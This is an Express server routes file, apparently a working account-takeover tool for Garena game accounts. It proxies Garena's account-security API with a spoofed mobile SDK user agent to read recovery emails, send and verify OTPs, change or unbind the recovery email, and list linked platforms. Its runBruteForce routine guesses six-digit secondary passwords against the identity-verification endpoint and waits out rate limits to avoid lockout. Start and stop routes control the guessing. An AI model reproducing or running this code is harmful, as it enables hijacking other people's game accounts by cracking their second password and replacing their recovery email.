
import type { Express } from "express";
import { createServer, type Server } from "http";
import { storage } from "./storage";
import { api } from "@shared/routes";
import { z } from "zod";

let bruteForceState = {
  isRunning: false,
  access_token: "",
  attempts: 0,
  currentCode: "",
  found: false,
  foundCode: "",
  lastError: "",
  isRateLimited: false,
  nextAttemptTime: 0,
  codesTried: new Set<string>()
};

const commonCodes = ["123456", "111111", "000000", "123123", "654321", "999999", "888888", "777777", "121212"];

async function runBruteForce() {
  if (!bruteForceState.isRunning || bruteForceState.found) return;

  if (Date.now() < bruteForceState.nextAttemptTime) {
    setTimeout(runBruteForce, 1000);
    return;
  }

  // Pick next code
  let code = "";
  for (const c of commonCodes) {
    if (!bruteForceState.codesTried.has(c)) {
      code = c;
      break;
    }
  }

  if (!code) {
    while (true) {
      const randomCode = Math.floor(Math.random() * 1000000).toString().padStart(6, '0');
      if (!bruteForceState.codesTried.has(randomCode)) {
        code = randomCode;
        break;
      }
    }
  }

  bruteForceState.currentCode = code;
  bruteForceState.codesTried.add(code);
  bruteForceState.attempts++;

  try {
    const url = "https://ffmconnect.live.gop.garenanow.com/game/account_security/bind:verify_identity";
    const bodyParams = new URLSearchParams({
      app_id: "100067",
      access_token: bruteForceState.access_token,
      secondary_password: code
    });

    const response = await fetch(url, {
      method: 'POST',
      headers: {
        'User-Agent': "GarenaMSDK/4.0.19P10(ASUS_Z01QD ;Android 9;en;US;)",
        'Content-Type': "application/x-www-form-urlencoded",
        'X-Requested-With': "com.garena.game.kgid"
      },
      body: bodyParams.toString()
    });

    const data = await response.json();
    console.log(`Automation testing code ${code}:`, data);

    // Update state with last response for frontend display
    bruteForceState.lastError = `Code ${code}: ${JSON.stringify(data)}`;

    if (data.result === 0) {
      bruteForceState.found = true;
      bruteForceState.foundCode = code;
      bruteForceState.isRunning = false;
      return;
    } else if (data.result === 100001 || data.result === 100002 || data.error === 'error_login_fail_limit') { 
      bruteForceState.isRateLimited = true;
      bruteForceState.nextAttemptTime = Date.now() + 60000; // Wait 1 minute
    } else {
      bruteForceState.isRateLimited = false;
    }
  } catch (error) {
    bruteForceState.lastError = error instanceof Error ? error.message : "Network error";
  }

  if (bruteForceState.isRunning) {
    setTimeout(runBruteForce, 2000); // 2 second delay between attempts
  }
}

function convert(s: number): string {
  const d = Math.floor(s / 86400);
  const h = Math.floor((s % 86400) / 3600);
  const m = Math.floor((s % 3600) / 60);
  const sec = s % 60;
  return `${d} Day ${h} Hour ${m} Min ${sec} Sec`;
}

export async function registerRoutes(
  httpServer: Server,
  app: Express
): Promise<Server> {
  
  app.get(api.garena.getBindInfo.path, async (req, res) => {
    try {
      // Validate input using Zod
      const queryResult = api.garena.getBindInfo.input.safeParse(req.query);
      
      if (!queryResult.success) {
        return res.status(400).json({ error: "Access token is required" });
      }

      const { access_token } = queryResult.data;

      const url = "https://100067.connect.garena.com/game/account_security/bind:get_bind_info";
      const params = new URLSearchParams({
        app_id: "100067",
        access_token: access_token
      });

      const response = await fetch(`${url}?${params.toString()}`, {
        method: 'GET',
        headers: {
          'User-Agent': "GarenaMSDK/4.0.19P10(ASUS_Z01QD ;Android 9;en;US;)",
          'Connection': "Keep-Alive",
          'Accept-Encoding': "gzip",
          'X-Requested-With': "com.garena.game.kgid"
        }
      });

      if (response.ok) {
        const data = await response.json();
        
        const email = data.email || "";
        const email_to_be = data.email_to_be || "";
        const countdown = data.request_exec_countdown || 0;
        
        let summary = "";
        if (email === "" && email_to_be !== "") {
            summary = `Pending email confirmation: ${email_to_be} - Confirms in: ${convert(countdown)}`;
        } else if (email !== "" && email_to_be === "") {
            summary = `Email confirmed: ${email}`;
        } else if (email === "" && email_to_be === "") {
            summary = "No recovery email set";
        }

        const result = {
          status: "success",
          status_code: response.status,
          data: {
            current_email: email,
            pending_email: email_to_be,
            countdown_seconds: countdown,
            countdown_human: countdown > 0 ? convert(countdown) : "0",
            raw_response: data
          },
          summary: summary
        };
        
        return res.json(result);
      } else {
        const text = await response.text();
        return res.status(response.status).json({
          status: "error",
          status_code: response.status,
          error: `API returned status code: ${response.status}`,
          response_text: text.substring(0, 500)
        });
      }
    } catch (error) {
      console.error("Proxy error:", error);
      return res.status(500).json({
        status: "error",
        error: error instanceof Error ? error.message : "Internal Server Error"
      });
    }
  });

  app.post(api.garena.sendCode.path, async (req, res) => {
    try {
      const validated = api.garena.sendCode.input.safeParse(req.body);
      if (!validated.success) return res.status(400).json({ error: validated.error.message });

      const { access_token, security_code, email } = validated.data;
      
      const url = "https://100067.connect.garena.com/game/account_security/bind:send_otp";
      
      const bodyParams = new URLSearchParams({
        app_id: "100067",
        access_token,
        locale: "en_IN"
      });

      if (email) {
        bodyParams.append("email", email);
      }
      
      if (security_code) {
        bodyParams.append("security_code", security_code);
      }

      console.log(`Sending POST request to: ${url}`);
      console.log(`Body: ${bodyParams.toString()}`);

      const response = await fetch(url, {
        method: 'POST',
        headers: {
          'User-Agent': "GarenaMSDK/4.0.19P10(ASUS_Z01QD ;Android 9;en;US;)",
          'Connection': "Keep-Alive",
          'Accept': "*/*",
          'X-Requested-With': "com.garena.game.kgid",
          'Content-Type': "application/x-www-form-urlencoded"
        },
        body: bodyParams.toString()
      });

      const data = await response.json();
      console.log("Garena API Response:", JSON.stringify(data, null, 2));
      
      return res.status(200).json({ 
        status: data.result === 0 ? "success" : "error", 
        data: {
          result: data.result,
          message: data.result === 0 ? "OTP sent successfully" : "Failed to send OTP"
        }
      });
    } catch (error) {
      console.error("Proxy Error:", error);
      return res.status(500).json({ error: error instanceof Error ? error.message : "Internal Server Error" });
    }
  });

  app.post(api.garena.changeEmail.path, async (req, res) => {
    try {
      const validated = api.garena.changeEmail.input.safeParse(req.body);
      if (!validated.success) return res.status(400).json({ error: validated.error.message });

      const { access_token, new_email, verification_code, security_code } = validated.data;
      
      // Step 1: Verify the OTP
      const verifyUrl = "https://100067.connect.garena.com/game/account_security/bind:verify_otp";
      const verifyBody = new URLSearchParams({
        app_id: "100067",
        access_token,
        otp: verification_code,
        email: new_email
      });

      console.log(`Sending POST request to verify OTP: ${verifyUrl}`);

      const verifyResponse = await fetch(verifyUrl, {
        method: 'POST',
        headers: {
          'User-Agent': "GarenaMSDK/4.0.19P10(ASUS_Z01QD ;Android 9;en;US;)",
          'Connection': "Keep-Alive",
          'Accept': "*/*",
          'X-Requested-With': "com.garena.game.kgid",
          'Content-Type': "application/x-www-form-urlencoded"
        },
        body: verifyBody.toString()
      });

      const verifyData = await verifyResponse.json();
      console.log("Verify OTP Response:", JSON.stringify(verifyData, null, 2));

      if (verifyData.result !== 0) {
        return res.status(200).json({ status: "error", data: verifyData });
      }

      // Step 2: Create the bind request
      const bindUrl = "https://100067.connect.garena.com/game/account_security/bind:create_bind_request";
      const bindBody = new URLSearchParams({
        app_id: "100067",
        access_token,
        verifier_token: verifyData.verifier_token,
        email: new_email
      });

      if (security_code) {
        bindBody.append("secondary_password", security_code);
      }

      console.log(`Sending POST request to create bind: ${bindUrl}`);

      const bindResponse = await fetch(bindUrl, {
        method: 'POST',
        headers: {
          'User-Agent': "GarenaMSDK/4.0.19P10(ASUS_Z01QD ;Android 9;en;US;)",
          'Connection': "Keep-Alive",
          'Accept': "*/*",
          'X-Requested-With': "com.garena.game.kgid",
          'Content-Type': "application/x-www-form-urlencoded"
        },
        body: bindBody.toString()
      });

      const bindData = await bindResponse.json();
      console.log("Create Bind Response:", JSON.stringify(bindData, null, 2));

      return res.status(200).json({ 
        status: bindData.result === 0 ? "success" : "error", 
        data: {
          result: bindData.result,
          message: bindData.result === 0 ? "Email change request created" : "Failed to change email"
        }
      });
    } catch (error) {
      console.error("Change Email Error:", error);
      return res.status(500).json({ error: error instanceof Error ? error.message : "Internal Server Error" });
    }
  });

  app.post(api.garena.cancelRequest.path, async (req, res) => {
    try {
      const validated = api.garena.cancelRequest.input.safeParse(req.body);
      if (!validated.success) return res.status(400).json({ error: validated.error.message });

      const { access_token } = validated.data;
      const url = "https://100067.connect.garena.com/game/account_security/bind:cancel_request";
      
      const bodyParams = new URLSearchParams({
        app_id: "100067",
        access_token
      });

      const response = await fetch(url, {
        method: 'POST',
        headers: {
          'User-Agent': "GarenaMSDK/4.0.19P10(ASUS_Z01QD ;Android 9;en;US;)",
          'Connection': "Keep-Alive",
          'Accept': "*/*",
          'X-Requested-With': "com.garena.game.kgid",
          'Content-Type': "application/x-www-form-urlencoded"
        },
        body: bodyParams.toString()
      });

      const data = await response.json();
      return res.status(200).json({ 
        status: data.result === 0 ? "success" : "error", 
        data: {
          result: data.result,
          message: data.result === 0 ? "Recovery email request cancelled" : "Failed to cancel request"
        }
      });
    } catch (error) {
      return res.status(500).json({ error: error instanceof Error ? error.message : "Internal Server Error" });
    }
  });

  app.get(api.garena.getPlatforms.path, async (req, res) => {
    try {
      const validated = api.garena.getPlatforms.input.safeParse(req.query);
      if (!validated.success) return res.status(400).json({ error: validated.error.message });

      const { access_token } = validated.data;
      const url = "https://100067.connect.garena.com/bind/app/platform/info/get";
      
      const response = await fetch(`${url}?access_token=${access_token}`, {
        method: 'GET',
        headers: {
          'User-Agent': "GarenaMSDK/4.0.19P10(ASUS_Z01QD ;Android 9;en;US;)",
          'Connection': "Keep-Alive",
          'X-Requested-With': "com.garena.game.kgid"
        }
      });

      const data = await response.json();
      const platformsMap: Record<number, string> = {
        3: "Facebook",
        8: "Gmail",
        10: "iCloud",
        5: "VK",
        11: "Twitter",
        7: "Huawei"
      };

      return res.status(200).json({ 
        status: "success", 
        data: {
          bounded_accounts: data.bounded_accounts || [],
          available_platforms: data.available_platforms || [],
          platforms_map: platformsMap
        }
      });
    } catch (error) {
      return res.status(500).json({ error: error instanceof Error ? error.message : "Internal Server Error" });
    }
  });

  app.post(api.garena.verifyIdentity.path, async (req, res) => {
    try {
      const validated = api.garena.verifyIdentity.input.safeParse(req.body);
      if (!validated.success) return res.status(400).json({ error: validated.error.message });

      const { access_token, secondary_password } = validated.data;
      const url = "https://ffmconnect.live.gop.garenanow.com/game/account_security/bind:verify_identity";
      
      const bodyParams = new URLSearchParams({
        app_id: "100067",
        access_token,
        secondary_password
      });

      const response = await fetch(url, {
        method: 'POST',
        headers: {
          'User-Agent': "GarenaMSDK/4.0.19P10(ASUS_Z01QD ;Android 9;en;US;)",
          'Content-Type': "application/x-www-form-urlencoded",
          'X-Requested-With': "com.garena.game.kgid"
        },
        body: bodyParams.toString()
      });

      const data = await response.json();
      return res.status(200).json({
        status: data.result === 0 ? "success" : "error",
        result: data.result,
        identity_token: data.identity_token,
        message: data.result === 0 ? "Identity verified" : "Verification failed"
      });
    } catch (error) {
      return res.status(500).json({ error: error instanceof Error ? error.message : "Internal Server Error" });
    }
  });

  app.post(api.garena.unbindIdentity.path, async (req, res) => {
    try {
      const validated = api.garena.unbindIdentity.input.safeParse(req.body);
      if (!validated.success) return res.status(400).json({ error: validated.error.message });

      const { access_token, identity_token } = validated.data;
      const url = "https://ffmconnect.live.gop.garenanow.com/game/account_security/bind:unbind_identity";
      
      const bodyParams = new URLSearchParams({
        app_id: "100067",
        access_token,
        identity_token
      });

      const response = await fetch(url, {
        method: 'POST',
        headers: {
          'User-Agent': "GarenaMSDK/4.0.19P10(ASUS_Z01QD ;Android 9;en;US;)",
          'Content-Type': "application/x-www-form-urlencoded",
          'X-Requested-With': "com.garena.game.kgid"
        },
        body: bodyParams.toString()
      });

      const data = await response.json();
      return res.status(200).json({
        status: data.result === 0 ? "success" : "error",
        result: data.result,
        message: data.result === 0 ? "Recovery unbind successful" : "Unbind failed"
      });
    } catch (error) {
      return res.status(500).json({ error: error instanceof Error ? error.message : "Internal Server Error" });
    }
  });

  app.post(api.garena.startBruteForce.path, async (req, res) => {
    const validated = api.garena.startBruteForce.input.safeParse(req.body);
    if (!validated.success) return res.status(400).json({ error: validated.error.message });

    bruteForceState = {
      isRunning: true,
      access_token: validated.data.access_token,
      attempts: 0,
      currentCode: "",
      found: false,
      foundCode: "",
      lastError: "",
      isRateLimited: false,
      nextAttemptTime: 0,
      codesTried: new Set<string>()
    };

    runBruteForce();
    return res.json({ status: "started" });
  });

  app.post(api.garena.stopBruteForce.path, async (req, res) => {
    bruteForceState.isRunning = false;
    return res.json({ status: "stopped" });
  });

  app.get(api.garena.getBruteForceStatus.path, async (req, res) => {
    return res.json({
      isRunning: bruteForceState.isRunning,
      currentCode: bruteForceState.currentCode,
      attempts: bruteForceState.attempts,
      found: bruteForceState.found,
      foundCode: bruteForceState.foundCode,
      lastError: bruteForceState.lastError,
      isRateLimited: bruteForceState.isRateLimited,
      nextAttemptTime: bruteForceState.nextAttemptTime
    });
  });

  return httpServer;
}
